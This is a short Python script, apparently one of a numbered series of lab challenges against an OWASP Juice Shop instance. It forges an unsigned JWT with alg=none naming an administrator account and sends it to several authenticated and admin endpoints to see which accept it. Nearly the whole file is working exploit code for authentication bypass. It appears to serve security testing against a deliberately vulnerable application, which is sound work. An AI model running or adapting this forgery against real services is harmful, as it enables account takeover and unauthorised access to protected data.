#!/usr/bin/env python3
"""
juice_challenge_06_jwt_forgery.py — JWT forgery with alg=none.

We craft a raw JWT whose header sets alg=none and whose sub claim is a
privileged identity, then present it to authenticated endpoints. If the server
accepts an unsigned / null-algorithm token, that's a JWT-forgery / broken-auth
detection pattern.
Run: python3 juice_challenge_06_jwt_forgery.py [--config path/to/juice_config.yaml]
"""
import argparse
import os
import sys

import requests

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
import juice_common as jc


def find_config():
    if os.path.exists("juice_config.yaml"):
        return "juice_config.yaml"
    return os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "juice_config.yaml")


def main():
    ap = argparse.ArgumentParser(description="JWT forgery (alg=none)")
    ap.add_argument("--config", default=find_config())
    args = ap.parse_args()

    cfg = jc.load_config(args.config)
    base = jc.base_url(cfg)
    tout = jc.timeout(cfg)
    admin = jc.known_emails(cfg)[0]

    forged = jc.make_jwt(sub=admin, alg="none")
    print(f"forged token: {forged[:60]}...")

    for path in ("/rest/user/whoami", "/rest/basket/1", "/api/Users/1",
                 "/rest/admin/application-configuration"):
        try:
            r = requests.get(f"{base}{path}", headers=jc.auth_headers(forged, jc.consumer_headers(806)), timeout=tout)
        except requests.RequestException as e:
            print(f"{path:45} -> error: {e}")
            continue
        accepted = r.status_code in (200, 201)
        print(f"{path:45} -> HTTP {r.status_code} {'[ACCEPTED]' if accepted else ''}")

    print("\nDone — JWT alg=none forgery pattern exercised.")


if __name__ == "__main__":
    main()
